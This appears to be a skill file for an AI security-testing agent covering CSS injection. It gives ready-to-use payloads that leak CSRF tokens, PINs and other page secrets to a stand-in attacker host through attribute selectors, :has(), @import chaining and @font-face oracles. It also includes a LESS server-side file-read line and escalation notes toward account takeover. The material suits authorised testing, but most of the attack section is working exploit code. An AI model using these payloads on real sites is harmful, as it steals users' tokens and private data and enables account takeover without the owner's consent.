---
name: css-injection
description: "CSS injection / data exfiltration. Use when you can inject CSS or a <style> block (but not JS, e.g. CSP blocks script) and want to leak tokens, input values or text."
metadata:
  user-invocable: "true"
---

# CSS Injection

## Shortcut
When you can inject CSS but not JS, leak secrets with attribute selectors that trigger a background-image request on match. Brute-force a token char-by-char with `[value^="a"]`, exfiltrating each prefix to your server. Use `@import` chaining (SIC) to avoid reloads, `@font-face unicode-range` as a char-presence oracle.

## Detection
- Inject `*{background:url(//YOURHOST/hit)}` — a hit on your server confirms CSS executes.
- Look at the CSP first: `style-src` must take your CSS, `img-src` or `font-src` must let the request out (csp-bypass).
- Confirm you can target a secret element: `input[name=csrf][value^="a"]{...}` fires only when the prefix matches.

## Payloads
Steal token prefix-by-prefix (loop a->z0-9, extend on each hit):
```css
input[name="csrf"][value^="a"]{background:url(//attacker/?a)}
input[name="csrf"][value^="ab"]{background:url(//attacker/?ab)}
```
Hidden input -> style a visible sibling:
```css
input[name="csrf"][value^="a"] + * {background:url(//attacker/?a)}
div:has(input[value="1234"]){background:url(//attacker/?pin=1234)}
```
Blind exfil via import chaining (no reload):
```html
<style>@import url(//attacker/staging?len=32)</style>
```
`@font-face` char-presence oracle:
```css
@font-face{font-family:p;src:url(//attacker/?A);unicode-range:U+0041}
#secret{font-family:p}
```
`image-set(attr(value))` no longer sends a request in current Chrome: read values with the selectors above.

## Bypasses
- JS blocked by CSP but `style-src` allows inline/import -> CSS exfil still works.
- Speed up: assign prefix check to `background` and suffix (`value$=`) to `border-image` to halve rounds.
- Ligature/scrollbar width oracle ([fontleak](https://github.com/adrgs/fontleak)) when network requests per-char are blocked.

## Escalation & Impact
- Exfiltrate CSRF token -> chain into CSRF/ATO; exfiltrate PII, PINs, OAuth tokens, 2FA secrets shown on the page.

## Proof
- One real value of your own test account, such as its CSRF token, rebuilt from the requests at your host.
- Then what it opens: with the token, one harmless change (cross-site-request-forgery).

## Do not report
- `[value^=]` on a field the user types into: it reads the attribute in the HTML, not what was typed, unless the app writes it back.
- A rule on a hidden input itself: it sends nothing. Use a sibling (`+ *`) or `:has()`.
- Changed colours or a moved button, with nothing read and no wrong click caused.

## Tools
- [blind-css-exfiltration](https://github.com/hackvertor/blind-css-exfiltration), [sic](https://github.com/d0nutptr/sic), [fontleak](https://github.com/adrgs/fontleak).

## References
- https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/CSS%20Injection
- https://portswigger.net/research/blind-css-exfiltration

## Also: LESS on the server
- Text put into LESS before it is compiled reads files: 1; @import (inline) 'file:///etc/hostname'; // and calls addresses. SugarCRM CVE-2024-58258: 13.0.4, 14.0.1.
